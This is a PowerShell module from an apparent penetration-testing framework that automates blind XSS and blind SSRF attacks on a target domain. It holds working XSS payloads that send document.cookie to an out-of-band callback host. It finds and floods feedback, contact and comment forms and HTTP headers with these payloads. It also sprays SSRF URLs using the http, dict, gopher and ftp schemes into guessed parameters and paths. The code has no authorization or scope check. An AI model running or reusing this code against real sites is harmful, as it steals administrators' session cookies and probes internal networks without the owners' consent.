#requires -Version 5.1
# PEN Framework - OOB / Blind Detection Module (Blind XSS, Blind SSRF via callbacks)

function Start-OOBScanner {
    param([string]$Domain, [string]$Url = "https://$Domain")
    Write-Log "Starting OOB/blind detection scan on $Domain" "Cyan" "*"
    $results = @()
    $channel = New-OOBChannel
    if (-not $channel) { Write-Log "Failed to create OOB channel" "Red" "!"; return $results }
    Write-Log "OOB callback channel: $($channel.url)" "Yellow" "*"
    $results += Invoke-BlindXSS -Domain $Domain -Channel $channel
    $results += Invoke-BlindSSRF -Domain $Domain -Channel $channel
    Write-Log "OOB scan complete - $($results.Count) findings" "Green" "*"
    return $results
}

function Invoke-BlindXSS {
    param([string]$Domain, [hashtable]$Channel)
    $results = @()
    $baseUrl = "https://$Domain"
    $cb = $Channel.url
    $blindPayloads = @(
        "<script>fetch('$cb/?bxss='+document.cookie)</script>",
        "<script>new Image().src='$cb/?c='+document.cookie</script>",
        [string]::Format("<img src=x onerror=""fetch('{0}/?e='+document.cookie)"">", $cb),
        [string]::Format("<input onfocus=""fetch('{0}/?f='+document.cookie)"" autofocus>", $cb),
        [string]::Format("<svg/onload=""fetch('{0}/?s='+document.cookie)"">", $cb),
        [string]::Format("""'><script>fetch('{0}/?x='+document.cookie)</script>", $cb),
        [string]::Format("';fetch('{0}/?x='+document.cookie+'');", $cb)
    )
    $blindEndpoints = @()
    $resp = Invoke-WebRequestSafe -Uri $baseUrl -Timeout 10
    if ($resp -and $resp.Content) {
        $formMatches = [regex]::Matches($resp.Content, '<form[^>]*action=["'']([^"''\s]+)["'']', [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
        foreach ($m in $formMatches) {
            $action = $m.Groups[1].Value
            $absolute = if ($action -match '^https?://') { $action } elseif ($action -match '^//') { "https:$action" } elseif ($action -match '^/') { "https://$Domain$action" } else { "https://$Domain/$action" }
            if ($absolute -notin $blindEndpoints) { $blindEndpoints += $absolute }
        }
        $feedbackPatterns = @('feedback', 'contact', 'support', 'report', 'bug', 'issue', 'ticket', 'help', 'comment', 'review', 'message', 'post', 'submit', 'form', 'enquiry', 'question', 'suggestion', 'complaint')
        foreach ($fp in $feedbackPatterns) {
            $urls = [regex]::Matches($resp.Content, "`"([^`"]*$fp[^`"]*)`"", [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
            foreach ($m in $urls) {
                $u = $m.Groups[1].Value
                if ($u -match '^/|^https?://') {
                    $abs = if ($u -match '^https?://') { $u } elseif ($u -match '^/') { "https://$Domain$u" } else { "https://$Domain/$u" }
                    if ($abs -notin $blindEndpoints) { $blindEndpoints += $abs }
                }
            }
        }
    }
    $blindEndpoints += @("/feedback", "/contact", "/support", "/report", "/api/feedback", "/api/contact", "/api/support", "/api/report", "/submit", "/api/submit", "/comment", "/api/comment", "/post", "/api/post")
    $blindEndpoints = $blindEndpoints | Select-Object -Unique

    $injected = 0
    foreach ($ep in $blindEndpoints) {
        foreach ($payload in $blindPayloads) {
            try {
                $body = @{message=$payload; feedback=$payload; comment=$payload; name="PENTest"; email="test@$Domain"; subject="Security Test"; user=$payload; bio=$payload; description=$payload; text=$payload; content=$payload} | ConvertTo-Json -Compress
                $resp = Invoke-WebRequestSafe -Uri $ep -Timeout 6 -Method POST -Body $body -ContentType "application/json"
                if ($resp -and ($resp.StatusCode -eq 200 -or $resp.StatusCode -eq 201 -or $resp.StatusCode -eq 302)) {
                    $injected++
                }
            } catch {}
        }
        if ($injected -gt 0) {
            Add-Finding -Type "OOB/" -Severity "High" -Domain $Domain -Url $ep -Finding "Blind XSS Payloads Injected ($injected)" -Detail "Injected $injected blind XSS payloads with callback $cb into $ep. If callbacks are received within 60s, blind XSS is confirmed." -Recommendation "Sanitize all user input before storing. Implement CSP headers." -Confidence 50
            Write-Log "  [BLIND XSS] $injected payloads -> $ep" "Yellow" "*"
            break
        }
    }

    try {
        $headersPayloads = @{
            "User-Agent" = $blindPayloads[0]
            "Referer" = "$cb/referer"
            "X-Forwarded-For" = "$cb/xff"
            "CF-Connecting-IP" = "$cb/cfip"
            "True-Client-IP" = "$cb/tcip"
        }
        foreach ($h in $headersPayloads.Keys) {
            $resp = Invoke-WebRequestSafe -Uri $baseUrl -Timeout 8 -Headers @{$h=$headersPayloads[$h]}
        }
        Add-Finding -Type "OOB/" -Severity "Medium" -Domain $Domain -Url $baseUrl -Finding "Blind XSS Payloads in HTTP Headers" -Detail "Injected blind XSS payloads in User-Agent, Referer, X-Forwarded-For, and other headers with callback $cb." -Recommendation "Sanitize log inputs to prevent stored XSS in admin panels." -Confidence 50
    } catch {}

    if (Test-OOBInteraction -ChannelId $Channel.id -PollMs 5000) {
        Add-Finding -Type "OOB/" -Severity "Critical" -Domain $Domain -Url $baseUrl -Finding "CONFIRMED Blind XSS (OOB Callback Received)" -Detail "OOB callback received from $cb. Blind XSS confirmed. An attacker can execute arbitrary JavaScript in the context of admin users viewing the stored data." -Recommendation "Immediately investigate which input vector triggered the callback. Sanitize all inputs. Implement CSP." -Confidence 95
        Write-Log "  [BLIND XSS] CONFIRMED via OOB callback!" "Red" "!"
    }

    return $results
}

function Invoke-BlindSSRF {
    param([string]$Domain, [hashtable]$Channel)
    $results = @()
    $baseUrl = "https://$Domain"
    $cb = $Channel.url
    $ssrfParams = @("url", "uri", "path", "dest", "redirect", "return", "link", "src", "href", "source", "page", "pages", "file", "filename", "doc", "document", "pdf", "load", "read", "data", "content", "image", "img", "media", "audio", "video", "css", "include", "import", "template", "theme", "style", "plugin", "module", "ajax", "endpoint", "api", "proxy", "webhook", "callback")
    $ssrfPaths = @("/api/fetch", "/api/proxy", "/api/load", "/api/import", "/api/download", "/api/image", "/api/redirect", "/api/url", "/proxy", "/fetch", "/image", "/images", "/img", "/cdn", "/static", "/media", "/upload", "/download", "/redirect", "/go", "/out", "/external", "/webhook", "/callback")

    $foundParams = @()
    $resp = Invoke-WebRequestSafe -Uri $baseUrl -Timeout 10
    if ($resp -and $resp.Content) {
        foreach ($sp in $ssrfParams) {
            $matches = [regex]::Matches($resp.Content, "`"([^`"]*$sp[=:][^`"]*)`"", [System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
            foreach ($m in $matches) {
                $v = $m.Groups[1].Value
                if ($v -notin $foundParams) { $foundParams += $v }
            }
        }
    }

    $testUrls = @()
    foreach ($p in $ssrfPaths) { $testUrls += "$baseUrl$p" }
    $foundParams | ForEach-Object {
        if ($_ -match 'https?://') {
            $paramUrl = $_.Trim()
            $testUrls += if ($paramUrl -match '^https?://') { $paramUrl } else { "$baseUrl/$paramUrl" }
        }
    }

    $injected = 0
    $protocols = @("http://$cb/ssrf", "https://$cb/ssrf", "dict://$cb/1337", "gopher://$cb/_TEST", "ftp://$cb/test")
    foreach ($tu in $testUrls) {
        $baseTest = $tu -replace '\{[^}]+\}', ''
        $baseTest = $baseTest -replace '=[^&]*', "=$([System.Net.WebUtility]::UrlEncode($protocols[0]))"
        try {
            $resp = Invoke-WebRequestSafe -Uri $baseTest -Timeout 5
            if ($resp) { $injected++ }
        } catch {}
    }

    foreach ($tu in $testUrls) {
        foreach ($proto in $protocols) {
            $testUrl = $tu
            $encodedProto = [System.Net.WebUtility]::UrlEncode($proto)
            foreach ($sp in $ssrfParams) { $testUrl = $testUrl -replace "$sp=[^&]*", "$sp=$encodedProto" }
            if ($testUrl -eq $tu) { $testUrl = "$tu?url=$encodedProto" }
            try {
                $resp = Invoke-WebRequestSafe -Uri $testUrl -Timeout 5
                if ($resp) { $injected++ }
            } catch {}
        }
    }

    if ($injected -gt 0) {
        Add-Finding -Type "OOB/" -Severity "High" -Domain $Domain -Url $baseUrl -Finding "Blind SSRF Payloads Injected ($injected)" -Detail "Injected $injected SSRF payloads with callback URL $cb. If callbacks received, blind SSRF is confirmed." -Recommendation "Restrict outbound HTTP from server. Validate and allowlist redirect/fetch targets." -Confidence 50
        Write-Log "  [BLIND SSRF] $injected payloads sent" "Yellow" "*"
    }

    if (Test-OOBInteraction -ChannelId $Channel.id -PollMs 7000) {
        Add-Finding -Type "OOB/" -Severity "Critical" -Domain $Domain -Url $baseUrl -Finding "CONFIRMED Blind SSRF (OOB Callback Received)" -Detail "OOB callback received from $cb. Blind SSRF confirmed. Server made an outbound request to attacker-controlled URL." -Recommendation "Immediately block outbound HTTP from server. Use URL allowlists. Consider network segmentation." -Confidence 95
        Write-Log "  [BLIND SSRF] CONFIRMED via OOB callback!" "Red" "!"
    }

    return $results
}

$global:SOOOBLoaded = $true
Write-Log "OOB Scanner module loaded" -Color "Green"
